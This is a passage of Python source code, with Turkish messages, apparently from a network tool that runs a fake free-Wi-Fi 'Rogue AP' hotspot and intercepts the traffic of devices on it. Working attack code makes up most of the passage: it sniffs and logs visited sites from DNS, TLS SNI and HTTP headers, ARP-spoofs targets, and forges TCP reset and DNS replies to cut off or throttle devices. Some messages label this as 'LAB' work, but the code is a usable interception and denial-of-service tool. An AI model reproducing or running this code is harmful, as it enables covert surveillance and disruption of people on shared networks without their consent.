        out = run(["powershell", "-NoProfile", "-Command", ps], timeout=5)
        state = "Off"
        clients = 0
        cur_ssid = self.ssid
        for line in out.splitlines():
            if line.startswith("STATE:"):
                state = line.split(":", 1)[1].strip()
            elif line.startswith("CLIENTS:"):
                try:
                    clients = int(line.split(":", 1)[1].strip())
                except ValueError:
                    pass
            elif line.startswith("SSID:"):
                val = line.split(":", 1)[1].strip()
                if val:
                    cur_ssid = val

        self.active = (state == "On")
        self._detect_virtual_adapter()
        return {
            "active": self.active,
            "ssid": cur_ssid,
            "password": self.password,
            "clients": clients,
            "virtual_iface": self.virtual_iface,
            "virtual_ip": self.virtual_ip,
        }

    def _detect_virtual_adapter(self):
        self.virtual_iface = None
        self.virtual_ip = None
        main_iface = CTX.get("traffic").iface if CTX.get("traffic") else None
        wlan_keys = ("wi-fi direct", "wifi direct", "hosted", "hotspot", "virtual", "yerel ağ bağlantısı*", "local area connection*")
        for n, addrs in psutil.net_if_addrs().items():
            if n == main_iface:
                continue
            low_n = n.lower()
            if not any(k in low_n for k in wlan_keys):
                continue
            for a in addrs:
                if a.family == socket.AF_INET and a.address and not a.address.startswith("127.") and not a.address.startswith("169.254."):
                    self.virtual_iface = n
                    self.virtual_ip = a.address
                    return

    def start(self, ssid: str, password: str):
        if not IS_WIN:
            return False, "Windows dışı sistemlerde hostapd kullanılmalıdır."
        ssid = (ssid or "Ucretsiz_WiFi").strip()[:32]
        password = (password or "12345678").strip()
        if len(password) < 8:
            return False, "Wi-Fi şifresi en az 8 karakter olmalıdır."
        self.ssid = ssid
        self.password = password

        ps = f"""
        Add-Type -AssemblyName System.Runtime.WindowsRuntime
        $asTaskGeneric = ([System.WindowsRuntimeSystemExtensions].GetMethods() | Where-Object {{ $_.Name -eq 'AsTask' -and $_.GetParameters().Count -eq 1 -and $_.GetParameters()[0].ParameterType.Name -eq 'IAsyncOperation`1' }})[0]
        Function Await($WinRtTask, $ResultType) {{
            $asTask = $asTaskGeneric.MakeGenericMethod($ResultType)
            $netTask = $asTask.Invoke($null, @($WinRtTask))
            $netTask.Wait(-1) | Out-Null
            $netTask.Result
        }}
        $cp = [Windows.Networking.Connectivity.NetworkInformation,Windows.Networking.Connectivity,ContentType=WindowsRuntime]::GetInternetConnectionProfile()
        $tm = [Windows.Networking.NetworkOperators.NetworkOperatorTetheringManager,Windows.Networking.NetworkOperators,ContentType=WindowsRuntime]::CreateFromConnectionProfile($cp)
        $cfg = $tm.GetCurrentAccessPointConfiguration()
        $cfg.Ssid = '{ssid.replace("'", "''")}'
        $cfg.Passphrase = '{password.replace("'", "''")}'
        $action = $tm.ConfigureAccessPointAsync($cfg)
        $action.AsTask().Wait() | Out-Null
        $res = Await ($tm.StartTetheringAsync()) ([Windows.Networking.NetworkOperators.NetworkOperatorTetheringOperationResult])
        Write-Output $res.Status
        """
        out = run(["powershell", "-NoProfile", "-Command", ps], timeout=12)
        if "Success" in out or "InProgress" in out:
            self.active = True
            time.sleep(1.0)
            self._detect_virtual_adapter()
            set_ip_forwarding(True)
            add_event("yeni", f"Sahte Wi-Fi (Rogue AP) başlatıldı: '{ssid}' (IP: {self.virtual_ip or '192.168.137.1'})")
            sc_ref = CTX.get("scanner")
            if sc_ref and not sc_ref.scanning:
                threading.Thread(target=sc_ref.scan, daemon=True).start()
            return True, f"Sahte Wi-Fi '{ssid}' aktif edildi!"
        return False, f"Başlatılamadı (Wi-Fi adaptörünüz Hotspot desteklemiyor olabilir): {out.strip()}"

    def stop(self):
        if not IS_WIN:
            return True, "Durduruldu"
        ps = """
        Add-Type -AssemblyName System.Runtime.WindowsRuntime
        $asTaskGeneric = ([System.WindowsRuntimeSystemExtensions].GetMethods() | Where-Object { $_.Name -eq 'AsTask' -and $_.GetParameters().Count -eq 1 -and $_.GetParameters()[0].ParameterType.Name -eq 'IAsyncOperation`1' })[0]
        Function Await($WinRtTask, $ResultType) {
            $asTask = $asTaskGeneric.MakeGenericMethod($ResultType)
            $netTask = $asTask.Invoke($null, @($WinRtTask))
            $netTask.Wait(-1) | Out-Null
            $netTask.Result
        }
        $cp = [Windows.Networking.Connectivity.NetworkInformation,Windows.Networking.Connectivity,ContentType=WindowsRuntime]::GetInternetConnectionProfile()
        $tm = [Windows.Networking.NetworkOperators.NetworkOperatorTetheringManager,Windows.Networking.NetworkOperators,ContentType=WindowsRuntime]::CreateFromConnectionProfile($cp)
        $res = Await ($tm.StopTetheringAsync()) ([Windows.Networking.NetworkOperators.NetworkOperatorTetheringOperationResult])
        Write-Output $res.Status
        """
        run(["powershell", "-NoProfile", "-Command", ps], timeout=10)
        self.active = False
        add_event("bilgi", "Sahte Wi-Fi (Rogue AP) yayını durduruldu.")
        return True, "Sahte Wi-Fi durduruldu"


# ---------------------------------------------------------------- DPI & Hibrit Ağ Kesici / İzleyici
def extract_tls_sni(payload: bytes) -> str:
    try:
        if len(payload) < 43 or payload[0] != 0x16 or payload[5] != 0x01:
            return ""
        idx = 43
        sess_len = payload[idx]
        idx += 1 + sess_len
        if idx + 2 > len(payload):
            return ""
        cs_len = int.from_bytes(payload[idx:idx + 2], "big")
        idx += 2 + cs_len
        if idx + 1 > len(payload):
            return ""
        comp_len = payload[idx]
        idx += 1 + comp_len
        if idx + 2 > len(payload):
            return ""
        ext_end = idx + 2 + int.from_bytes(payload[idx:idx + 2], "big")
        idx += 2
        while idx + 4 <= ext_end and idx + 4 <= len(payload):
            ext_type = int.from_bytes(payload[idx:idx + 2], "big")
            ext_len = int.from_bytes(payload[idx + 2:idx + 4], "big")
            idx += 4
            if ext_type == 0x0000 and idx + 5 <= len(payload):
                name_len = int.from_bytes(payload[idx + 3:idx + 5], "big")
                if idx + 5 + name_len <= len(payload):
                    return payload[idx + 5:idx + 5 + name_len].decode("ascii", errors="ignore")
            idx += ext_len
    except Exception:
        pass
    return ""


def get_virtual_wlan_nets():
    """Sanal WLAN / Hotspot / Wi-Fi Direct arayüzlerinin gerçek IP ve alt ağ (netmask) bilgilerini döndürür."""
    fw = CTX.get("fake_wifi")
    tr = CTX.get("traffic")
    sc = CTX.get("scanner")
    main_iface = tr.iface if tr else None
    v_iface_hint = fw.virtual_iface if fw else None
    v_ip_hint = fw.virtual_ip if fw else None

    nets = []
    seen_nets = set()
    v_ips = set()
    if v_ip_hint:
        v_ips.add(v_ip_hint)

    wlan_keys = ("wi-fi direct", "wifi direct", "hosted", "hotspot", "virtual", "yerel ağ bağlantısı*", "local area connection*")
    for if_name, addrs in psutil.net_if_addrs().items():
        if if_name == main_iface:
            continue
        low_n = if_name.lower()
        is_v_if = (v_iface_hint and if_name == v_iface_hint) or any(k in low_n for k in wlan_keys)
        if not is_v_if:
            continue
        for a in addrs:
            if a.family == socket.AF_INET and a.address and not a.address.startswith("127.") and not a.address.startswith("169.254."):
                v_ips.add(a.address)
                try:
                    n_obj = ipaddress.ip_network(f"{a.address}/{a.netmask or '255.255.255.0'}", strict=False)
                    if sc and n_obj == sc.net:
                        continue
                    s_n = str(n_obj)
                    if s_n not in seen_nets:
                        seen_nets.add(s_n)
                        nets.append((if_name, a.address, n_obj))
                except ValueError:
                    pass

    if not nets and v_ip_hint:
        try:
            n_obj = ipaddress.ip_network(f"{v_ip_hint}/24", strict=False)
            if not sc or n_obj != sc.net:
                nets.append((v_iface_hint or "VirtualWLAN", v_ip_hint, n_obj))
        except ValueError:
            pass

    return nets, v_ips


class DeviceInspector:
    def __init__(self, iface, gateway_ip, own_ip, own_mac, ids_engine=None):
        self.iface = iface
        self.gateway_ip = gateway_ip
        self.own_ip = own_ip
        self.own_mac = own_mac.replace("-", ":").lower()
        self.ids_engine = ids_engine
        self.modes = {}            # ip -> {"mode": "block"|"watch"|"throttle", "mac": "..."}
        self.blocked_domains = {}
        self.dev_stats = {}
        self.gw_mac = None
        self.lock = threading.Lock()
        self.stop_event = threading.Event()
        self.sniffer = None
        self.hotspot_sniffer = None
        self.last_dns_seen = {}
        self.last_conn_seen = {}
        self.last_passive_scan = 0.0
        self._arp_err_logged = False
        self.kick_states = {}  # ip -> dict with started_at, last_post_rx, last_post_tx, verified, status_label, reason
        self.domain_block_states = {}  # (ip, domain) -> dict with hit_count, last_hit, status_label, reason, has_arp
        self.incoming_pings = {}       # src_ip -> dict tracking pings sent to own_ip
        self._ping_alert_ts = {}       # src_ip -> monotonic timestamp of last alert

        if HAS_SCAPY:
            threading.Thread(target=self._arp_loop, daemon=True).start()
            self._start_sniffer()

    def _ensure_dev(self, ip):
        if ip not in self.dev_stats:
            self.dev_stats[ip] = {
                "rx": 0, "tx": 0, "prev_rx": 0, "prev_tx": 0,
                "down_kbps": 0.0, "up_kbps": 0.0,
                "peak_down_kbps": 0.0, "peak_up_kbps": 0.0,
                "history": deque(maxlen=DEV_HIST_LEN),
                "timeline": deque(maxlen=200),
                "sites": deque(maxlen=120),
                "remote_ips": deque(maxlen=50),
                "app_hits": Counter(),
                "current_app": "Bekleniyor...",
            }
        return self.dev_stats[ip]

    def _get_device_label(self, ip):
        sc = CTX.get("scanner")
        if sc:
            for d in sc.devices:
                if d["ip"] == ip:
                    return d.get("alias") or d.get("hostname") or d.get("device_type") or ip
        return ip

    def _add_step(self, ip, step_type, title, detail=""):
        st = self._ensure_dev(ip)
        now_str = datetime.now().strftime("%H:%M:%S")
        if st["timeline"] and st["timeline"][0]["title"] == title and st["timeline"][0]["type"] == step_type:
            st["timeline"][0]["time"] = now_str
            st["timeline"][0]["count"] = st["timeline"][0].get("count", 1) + 1
            return
        st["timeline"].appendleft({
            "time": now_str,
            "type": step_type,
            "title": title,
            "detail": detail,
            "count": 1
        })

    def _start_sniffer(self):
        try:
            self.sniffer = AsyncSniffer(
                iface=self.iface,
                prn=self._on_packet,
                store=False
            )
            self.sniffer.start()
        except Exception as e:
            add_event("uyarı", f"Paket dinleyici başlatılamadı (Npcap kontrol edin): {e}")

    def restart_sniffer(self):
        """Adaptör yeniden başlatıldığında (örn. MAC değişimi) Scapy dinleyicisini tazeler."""
        if not HAS_SCAPY:
            return
        if self.sniffer:
            try:
                self.sniffer.stop()
            except Exception:
                pass
            self.sniffer = None
        time.sleep(0.4)
        self._start_sniffer()

    def attach_hotspot_sniffer(self, v_iface):
        if not HAS_SCAPY or not v_iface or self.hotspot_sniffer:
            return
        try:
            self.hotspot_sniffer = AsyncSniffer(
                iface=v_iface,
                prn=self._on_packet,
                store=False
            )
            self.hotspot_sniffer.start()
            add_event("bilgi", f"Sahte Wi-Fi arayüzü dinlemeye bağlandı: {v_iface}")
        except Exception:
            pass

    def _record_site(self, src_ip, raw_domain, proto="DNS"):
        raw_domain = raw_domain.rstrip(".").lower()
        if not raw_domain or "." not in raw_domain or raw_domain.endswith(".arpa") or raw_domain.endswith(".local"):
            return

        clean_site, brand, is_noise = parse_clean_site(raw_domain)

        blocked_set = self.blocked_domains.get(src_ip, set())
        is_blocked = any(
            clean_site == b or clean_site.endswith("." + b) or
            raw_domain == b or raw_domain.endswith("." + b)
            for b in blocked_set
        )

        now_ts = time.monotonic()
        key = (src_ip, clean_site)
        if now_ts - self.last_dns_seen.get(key, 0) < 4.0 and not is_blocked:
            return
        self.last_dns_seen[key] = now_ts

        now_str = datetime.now().strftime("%H:%M:%S")
        dev_name = self._get_device_label(src_ip)
        st = self._ensure_dev(src_ip)

        if not is_noise:
            st["app_hits"][brand] += 1
            st["current_app"] = f"{brand} ({clean_site})"

        entry = {
            "time": now_str,
            "ip": src_ip,
            "device_name": dev_name,
            "site": clean_site,
            "raw_domain": raw_domain,
            "brand": brand,
            "is_noise": is_noise,
            "proto": "ENGELLENDİ" if is_blocked else proto
        }
        DNS_LOGS.appendleft(entry)

        if not st["sites"] or st["sites"][0]["site"] != clean_site:
            st["sites"].appendleft(entry)

        if is_blocked:
            self._add_step(src_ip, "BLOCK", f"Engelli Siteye Erişim Engellendi: {clean_site}", f"Ham: {raw_domain}")
        elif not is_noise:
            self._add_step(src_ip, "APP", f"{brand} ({clean_site})", f"{proto} · {raw_domain}")
            evaluate_automation_rules("site", src_ip, "", dev_name, clean_site)

    def _record_incoming_ping(self, src_ip: str, dst_ip: str, eth_src: str = "", icmp_seq=None):
        if not src_ip or src_ip == self.own_ip:
            return
        if dst_ip != self.own_ip:
            return
        now_m = time.monotonic()
        now_str = datetime.now().strftime("%H:%M:%S")
        dev_name = self._get_device_label(src_ip)
        mac_clean = (eth_src or "").upper().replace(":", "-")
        if not mac_clean:
            sc = CTX.get("scanner")
            if sc:
                for d in sc.devices:
                    if d.get("ip") == src_ip and d.get("mac"):
                        mac_clean = d["mac"].upper().replace(":", "-")
                        break

        with self.lock:
            rec = self.incoming_pings.get(src_ip)
            if not rec:
                rec = {
                    "ip": src_ip,
                    "mac": mac_clean or "-",
                    "device_name": dev_name,
                    "count": 1,
                    "first_seen": now_str,
                    "last_seen": now_str,
                    "last_target": dst_ip,
                    "last_seq": icmp_seq,
                }
                self.incoming_pings[src_ip] = rec
            else:
                rec["count"] = int(rec.get("count", 0)) + 1
                rec["last_seen"] = now_str
                rec["last_target"] = dst_ip
                if mac_clean:
                    rec["mac"] = mac_clean
                if dev_name and dev_name != src_ip:
                    rec["device_name"] = dev_name
                if icmp_seq is not None:
                    rec["last_seq"] = icmp_seq

            last_al = self._ping_alert_ts.get(src_ip, 0.0)
            should_alert = (now_m - last_al) >= 5.0
            if should_alert:
                self._ping_alert_ts[src_ip] = now_m

        seq_txt = f" (seq={icmp_seq})" if icmp_seq is not None else ""
        self._add_step(
            src_ip,
            "MODE",
            f"Bu Cihaza Ping Gönderdi ({dst_ip})",
            f"{dev_name} · Toplam {rec['count']} ping{seq_txt}"
        )
        if should_alert:
            add_event(
                "uyarı",
                f"GELEN PING: {src_ip} ({dev_name}) cihazından IP'nize ({dst_ip}) ping gönderildi! (Toplam: {rec['count']})"
            )

    def _on_packet(self, pkt):
        if self.ids_engine:
            try:
                self.ids_engine.inspect_packet(pkt)
            except Exception:
                pass

        if pkt.haslayer(ARP):
            src_ip = pkt[ARP].psrc
            src_mac = pkt[ARP].hwsrc.replace(":", "-").upper()
            sc = CTX.get("scanner")
            if sc and src_ip and src_ip != "0.0.0.0":
                sc.mark_packet_seen(src_ip)
                sc.passive_observe(src_ip, src_mac, from_virtual=True)
                if src_ip not in sc.cache:
                    sc.request_passive_scan()
            return

        if not pkt.haslayer(IP) or not pkt.haslayer(Ether):
            return

        eth_src = pkt[Ether].src.lower()
        eth_dst = pkt[Ether].dst.lower()
        ip_l = pkt[IP]
        src, dst = ip_l.src, ip_l.dst
        length = len(pkt)

        sc_obs = CTX.get("scanner")
        if sc_obs:
            sc_obs.mark_packet_seen(src)
            v_nets_now, v_ips_now = get_virtual_wlan_nets()
            in_v_net = False
            try:
                addr_o = ipaddress.ip_address(src)
                in_v_net = any(addr_o in vn for _, _, vn in v_nets_now) or (src not in (self.gateway_ip, self.own_ip) and addr_o not in sc_obs.net)
            except ValueError:
                in_v_net = False
            if STEALTH_STATE.get("enabled") or in_v_net:
                sc_obs.passive_observe(src, eth_src.replace(":", "-").upper(), from_virtual=in_v_net)

        if pkt.haslayer(ICMP) and dst == self.own_ip and src != self.own_ip:
            icmp_l = pkt[ICMP]
            if getattr(icmp_l, "type", None) == 8:
                self._record_incoming_ping(src, dst, eth_src, getattr(icmp_l, "seq", None))

        with self.lock:
            src_info = self.modes.get(src)
            dst_info = self.modes.get(dst)

        src_mode = src_info["mode"] if src_info else None
        dst_mode = dst_info["mode"] if dst_info else None

        # Ağdan Atılan Cihaz İçin Agresif Çift Yönlü TCP RST + QUIC/UDP Engelleme (Sahte Wi-Fi Desteği Dahil)
        if src_mode == "block" or dst_mode == "block":
            try:
                blk_ip = src if src_mode == "block" else dst
                b_iface, _, b_src_mac, is_rogue_b = self._target_net_ctx(blk_ip)
                gw_m = (eth_dst if is_rogue_b else (self._get_gw_mac() or "ff:ff:ff:ff:ff:ff")).lower()
                if pkt.haslayer(TCP):
                    tcp_l = pkt[TCP]
                    if not (tcp_l.flags & 0x04):
                        rst_to_src = (
                            Ether(src=b_src_mac, dst=eth_src) /
                            IP(src=dst, dst=src) /
                            TCP(sport=tcp_l.dport, dport=tcp_l.sport,
                                seq=tcp_l.ack, ack=tcp_l.seq + 1, flags="RA")
                        )
                        rst_to_dst = (
                            Ether(src=b_src_mac, dst=(gw_m if src_mode == "block" else eth_src)) /
                            IP(src=src, dst=dst) /
                            TCP(sport=tcp_l.sport, dport=tcp_l.dport,
                                seq=tcp_l.seq, ack=tcp_l.ack + 1, flags="RA")
                        )
                        sendp([rst_to_src, rst_to_dst], iface=b_iface)
                elif pkt.haslayer(UDP) and src_mode == "block":
                    udp_l = pkt[UDP]
                    icmp_unreach = (
                        Ether(src=b_src_mac, dst=eth_src) /
                        IP(src=dst, dst=src) /
                        __import__("scapy.all", fromlist=["ICMP"]).ICMP(type=3, code=3) /
                        IP(src=src, dst=dst, proto=17) /
                        UDP(sport=udp_l.sport, dport=udp_l.dport)
                    )
                    sendp(icmp_unreach, iface=b_iface)
            except Exception:
                pass
            return

        # Hız Sınırlama (Throttle) Modu: Paketlerin %65'ini düşür ve TCP penceresini daralt
        if (src_mode == "throttle" or dst_mode == "throttle") and pkt.haslayer(TCP):
            if random.random() < 0.65:
                tcp_l = pkt[TCP]
                if not (tcp_l.flags & 0x04):
                    try:
                        rst = IP(src=dst, dst=src) / TCP(
                            sport=tcp_l.dport, dport=tcp_l.sport,
                            seq=tcp_l.ack, ack=tcp_l.seq + 1, flags="R"
                        )
                        send(rst, iface=self.iface)
                    except Exception:
                        pass
                return

        if src != self.gateway_ip and not src.startswith(("224.", "239.", "255.")):
            if src_info is None or eth_src == src_info["mac"]:
                self._ensure_dev(src)["tx"] += length

        if dst != self.gateway_ip and not dst.startswith(("224.", "239.", "255.")):
            if dst_info is None or eth_dst == dst_info["mac"]:
                self._ensure_dev(dst)["rx"] += length

        if src_mode in ("watch", "throttle") and eth_src == src_info["mac"]:
            if dst not in (self.gateway_ip, self.own_ip) and not dst.startswith(("192.168.", "10.", "172.", "224.", "239.", "255.")):
                now_m = time.monotonic()
                ckey = (src, dst)
                if now_m - self.last_conn_seen.get(ckey, 0) > 8.0:
                    self.last_conn_seen[ckey] = now_m
                    port_info = ""
                    if pkt.haslayer(TCP):
                        port_info = f"TCP:{pkt[TCP].dport}"
                    elif pkt.haslayer(UDP):
                        port_info = f"UDP:{pkt[UDP].dport}"
                    st = self._ensure_dev(src)
                    st["remote_ips"].appendleft({"time": datetime.now().strftime("%H:%M:%S"),
        "uptime_sec": int(max(0, time.monotonic() - BOOT_TIME_MONOTONIC)),
        "uptime_str": format_uptime(), "ip": dst, "proto": port_info})
                    self._add_step(src, "CONN", f"Dış Sunucu Bağlantısı: {dst}", port_info)

        if pkt.haslayer(DNS) and pkt.haslayer(DNSQR) and pkt[DNS].qr == 0:
            if src_info and eth_src != src_info["mac"]:
                return
            try:
                qname = pkt[DNSQR].qname.decode("utf-8", errors="ignore")
                self._record_site(src, qname, "DNS")

                clean_d = qname.rstrip(".").lower()
                clean_root, _, _ = parse_clean_site(clean_d)
                blocked_set = self.blocked_domains.get(src, set())
                matched_b = next((b for b in blocked_set if clean_d == b or clean_d.endswith("." + b) or clean_root == b), None)
                if matched_b:
                    with self.lock:
                        ds = self.domain_block_states.get((src, matched_b))
                        if ds:
                            ds["hit_count"] = ds.get("hit_count", 0) + 1
                            ds["last_hit"] = datetime.now().strftime("%H:%M:%S")
                            ds["status_label"] = "Engellendi (Onaylı)"
                            ds["reason"] = f"DNS Sinkhole yanıtı ({ds['hit_count']} istek kesildi)"
                    if pkt.haslayer(UDP):
                        qtype = pkt[DNSQR].qtype
                        rdata = "::" if qtype == 28 else "0.0.0.0"
                        spoof_l2 = (
                            Ether(src=self.own_mac, dst=eth_src) /
                            IP(dst=src, src=dst) /
                            UDP(dport=pkt[UDP].sport, sport=53) /
                            DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                                an=DNSRR(rrname=pkt[DNSQR].qname, type=qtype, ttl=5, rdata=rdata))
                        )
                        sendp(spoof_l2, iface=self.iface)
                        return
            except Exception:
                pass

        elif pkt.haslayer(TCP) and pkt[TCP].dport == 443 and len(pkt[TCP].payload) > 40:
            if src_info and eth_src != src_info["mac"]:
                return
            sni = extract_tls_sni(bytes(pkt[TCP].payload))
            if sni:
                self._record_site(src, sni, "HTTPS")
                clean_sni, _, _ = parse_clean_site(sni)
                blocked_set = self.blocked_domains.get(src, set())
                matched_sni_b = next((b for b in blocked_set if sni == b or sni.endswith("." + b) or clean_sni == b), None)
                if matched_sni_b:
                    with self.lock:
                        ds = self.domain_block_states.get((src, matched_sni_b))
                        if ds:
                            ds["hit_count"] = ds.get("hit_count", 0) + 1
                            ds["last_hit"] = datetime.now().strftime("%H:%M:%S")
                            ds["status_label"] = "Engellendi (Onaylı)"
                            ds["reason"] = f"TLS SNI TCP RST kesildi ({ds['hit_count']} istek)"
                    tcp_l = pkt[TCP]
                    try:
                        rst_client = (
                            Ether(src=self.own_mac, dst=eth_src) /
                            IP(src=dst, dst=src) /
                            TCP(sport=443, dport=tcp_l.sport,
                                seq=tcp_l.ack, ack=tcp_l.seq + len(pkt[TCP].payload), flags="RA")
                        )
                        sendp(rst_client, iface=self.iface)
                    except Exception:
                        pass
                    return

        elif pkt.haslayer(TCP) and pkt[TCP].dport == 80 and len(pkt[TCP].payload) > 10:
            if src_info and eth_src != src_info["mac"]:
                return
            try:
                raw = bytes(pkt[TCP].payload).decode("utf-8", errors="ignore")
                m = re.search(r"^Host:\s*([^\r\n:]+)", raw, re.M | re.I)
                if m:
                    self._record_site(src, m.group(1).strip(), "HTTP")
            except Exception:
                pass

        # Pasif mDNS (UDP 5353) / SSDP (UDP 1900) cihaz adı & marka/model keşfi
        if pkt.haslayer(UDP) and pkt[UDP].dport in (5353, 1900):
            try:
                raw_udp = bytes(pkt[UDP].payload)
                sc_ref = CTX.get("scanner")
                if sc_ref:
                    # .local mDNS isimlerini yakala (ör. Fatih-MacBook-Pro.local, _device-info._tcp.local)
                    m_local = re.findall(rb"([A-Za-z0-9\-]{2,45})\.local", raw_udp)
                    for m_item in m_local:
                        cand_host = m_item.decode("ascii", errors="ignore").strip()
                        low_c = cand_host.lower()
                        if cand_host and not low_c.startswith("_") and low_c not in ("local", "device-info", "airplay", "raop", "companion-link", "sleep-proxy"):
                            sc_ref.update_passive_identity(src, hostname=cand_host)
                            break
                    # mDNS TXT ve servis (_airplay, _raop, _smb) kayıtlarından model/macbook ipucu yakala
                    m_txt = re.findall(rb"(?:model|md|fn)=([A-Za-z0-9\- _./]{2,45})", raw_udp, re.I)
                    for t_item in m_txt:
                        t_val = t_item.decode("utf-8", errors="ignore").strip()
                        if t_val:
                            sc_ref.update_passive_identity(src, model_hint=t_val)
                    if b"_airplay" in raw_udp or b"_raop" in raw_udp or b"_companion-link" in raw_udp:
                        sc_ref.update_passive_identity(src, model_hint="Apple Cihaz (AirPlay)")
                    # SSDP Server / model ipuçlarını yakala
                    txt_udp = raw_udp.decode("utf-8", errors="ignore")
                    m_srv = re.search(r"^SERVER:\s*([^\r\n]+)", txt_udp, re.M | re.I)
                    if m_srv:
                        sc_ref.update_passive_identity(src, model_hint=m_srv.group(1).strip()[:70])
            except Exception:
                pass


    def verify_kick_states(self):
        """Ağdan atılan cihazlarda trafik akıp akmadığını kontrol ederek durumu doğrular."""
        now = time.monotonic()
        with self.lock:
            active_blocks = [(ip, dict(ks)) for ip, ks in self.kick_states.items()
                             if self.modes.get(ip, {}).get("mode") == "block"]

        for ip, ks in active_blocks:
            st = self._ensure_dev(ip)
            rx_now, tx_now = st["rx"], st["tx"]
            rx_delta = max(0, rx_now - ks.get("last_rx", rx_now))
            tx_delta = max(0, tx_now - ks.get("last_tx", tx_now))
            rate_kbps = st.get("down_kbps", 0.0) + st.get("up_kbps", 0.0)
            elapsed = now - ks.get("started_at", now)
            has_arp = ks.get("has_arp", True)

            traffic_flowing = (rx_delta > 2048 or tx_delta > 2048) or (rate_kbps > 4.0)

            if not HAS_SCAPY:
                status_label = "Atılamadı"
                verified = False
                reason = "Scapy/Npcap aktif değil"
            elif not has_arp and elapsed > 2.5:
                status_label = "Atılamadı"
                verified = False
                reason = "Modem MAC adresi çözümlenemedi (ARP engelli veya AP izolasyonu var)"
            elif traffic_flowing:
                status_label = "Atılamadı"
                verified = False
                reason = f"Trafik devam ediyor ({st.get('down_kbps', 0.0)}↓ / {st.get('up_kbps', 0.0)}↑ Kbps)"
                # Re-burst spoof & RST when traffic is still flowing
                info = self.modes.get(ip)
                if info:
                    threading.Thread(target=self._send_spoof_burst, args=(ip, info["mac"]), daemon=True).start()
            elif elapsed < 2.5:
                status_label = "Atılıyor..."
                verified = False
                reason = "ARP & TCP RST paketi gönderiliyor"
            else:
                status_label = "Atıldı"
                verified = True
                reason = "Trafik durdu, cihaz ağdan çıkarıldı (onaylandı)"

            prev_label = ks.get("status_label")
            with self.lock:
                if ip in self.kick_states:
                    self.kick_states[ip].update({
                        "last_rx": rx_now,
                        "last_tx": tx_now,
                        "last_check": now,
                        "verified": verified,
                        "status_label": status_label,
                        "reason": reason,
                    })

            if prev_label != status_label and status_label in ("Atıldı", "Atılamadı"):
                if status_label == "Atıldı":
                    self._add_step(ip, "MODE", "Ağdan Atıldı (Onaylandı)", reason)
                    add_event("bilgi", f"ONAYLANDI: {ip} cihazı ağdan atıldı ve trafiği kesildi")
                else:
                    self._add_step(ip, "BLOCK", "Ağdan Atılamadı! Trafik Sürüyor", reason)
                    add_event("uyarı", f"ATILAMADI: {ip} için 'Atıldı' ama trafik devam ediyor ({reason})")

    def tick_rates(self, dt):
        if dt <= 0:
            return
        for ip, st in list(self.dev_stats.items()):
            drx = max(0, st["rx"] - st["prev_rx"])
            dtx = max(0, st["tx"] - st["prev_tx"])
            dk = round((drx * 8 / 1000) / dt, 1)
            uk = round((dtx * 8 / 1000) / dt, 1)
            st["down_kbps"] = dk
            st["up_kbps"] = uk
            st["peak_down_kbps"] = max(st["peak_down_kbps"], dk)
            st["peak_up_kbps"] = max(st["peak_up_kbps"], uk)
            st["prev_rx"] = st["rx"]
            st["prev_tx"] = st["tx"]
            st["history"].append({"d": dk, "u": uk})
        self.verify_kick_states()

    def _get_gw_mac(self):
        if not self.gw_mac and self.gateway_ip:
            sc = CTX.get("scanner")
            if sc:
                for d in sc.devices:
                    if d.get("ip") == self.gateway_ip and d.get("mac"):
                        self.gw_mac = d["mac"].replace("-", ":").lower()
                        return self.gw_mac
                c_gw = sc.cache.get(self.gateway_ip)
                if c_gw and c_gw.get("mac"):
                    self.gw_mac = c_gw["mac"].replace("-", ":").lower()
                    return self.gw_mac
                try:
                    arp_m = read_arp(sc.net).get(self.gateway_ip)
                    if arp_m:
                        self.gw_mac = arp_m.replace("-", ":").lower()
                        return self.gw_mac
                except Exception:
                    pass
            if HAS_SCAPY:
                try:
                    mac_q = getmacbyip(self.gateway_ip)
                    if mac_q and mac_q.lower() != "ff:ff:ff:ff:ff:ff":
                        self.gw_mac = mac_q.lower()
                except Exception:
                    pass
        return self.gw_mac

    
    def _target_net_ctx(self, target_ip):
        v_nets, v_ips = get_virtual_wlan_nets()
        if target_ip and target_ip not in v_ips:
            for v_if, v_ip, v_net in v_nets:
                try:
                    if ipaddress.ip_address(target_ip) in v_net:
                        v_mac = self.own_mac
                        for n, addrs in psutil.net_if_addrs().items():
                            if n == v_if:
                                m_addr = next((a.address.replace(":", "-").lower() for a in addrs if a.family == psutil.AF_LINK), "")
                                if m_addr:
                                    v_mac = m_addr
                                break
                        return v_if, v_ip, v_mac, True
                except ValueError:
                    pass
        return self.iface, self.gateway_ip, self.own_mac, False

    def set_mode(self, target_ip, target_mac, mode):
        if not HAS_SCAPY:
            return False, "Scapy yüklü değil (pip install scapy)"
        fw = CTX.get("fake_wifi")
        v_gw = (fw.virtual_ip or "192.168.137.1") if (fw and fw.active) else None
        if target_ip in (self.own_ip, self.gateway_ip, v_gw):
            return False, "Modem, sanal ağ geçidi veya kendi bilgisayarınız üzerinde bu işlem yapılamaz!"

        if mode == "normal":
            return self.release(target_ip)

        clean_mac = target_mac.replace("-", ":").lower()
        with self.lock:
            self.modes[target_ip] = {"mode": mode, "mac": clean_mac}
            has_pass = any(v["mode"] in ("watch", "throttle") for v in self.modes.values())

        if mode == "block":
            st_now = self._ensure_dev(target_ip)
            gw_m = self._get_gw_mac()
            has_arp = bool(gw_m and clean_mac)
            with self.lock:
                self.kick_states[target_ip] = {
                    "started_at": time.monotonic(),
                    "last_rx": st_now["rx"],
                    "last_tx": st_now["tx"],
                    "last_check": time.monotonic(),
                    "verified": False,
                    "status_label": "Atılıyor...",
                    "reason": "ARP & TCP RST gönderiliyor, trafik kesintisi doğrulanıyor",
                    "has_arp": has_arp,
                }
            set_ip_forwarding(has_pass)
            set_fw_block(target_ip, False)
            threading.Thread(target=self._send_spoof_burst, args=(target_ip, clean_mac), daemon=True).start()
            self._add_step(target_ip, "MODE", "Ağdan Atılıyor (Doğrulanıyor)", "Güçlü ARP Burst + Çift Yönlü TCP RST + UDP/ICMP Drop")
            add_event("uyarı", f"LAB: {target_ip} cihazı için ağdan atma işlemi başlatıldı (doğrulanıyor)")
            return True, "Cihaz ağdan atılıyor (trafik doğrulanıyor)"
        elif mode == "throttle":
            set_fw_block(target_ip, False)
            set_ip_forwarding(True)
            self._send_spoof_burst(target_ip, clean_mac)
            self._add_step(target_ip, "MODE", "Bağlantı Hızı Kısıtlandı (QoS)", "Paket Geciktirme / Düşürme Aktif")
            add_event("uyarı", f"LAB: {target_ip} cihazının internet hızı sınırlandırıldı")
            return True, "Hız sınırlama aktif"
        else:
            set_fw_block(target_ip, False)
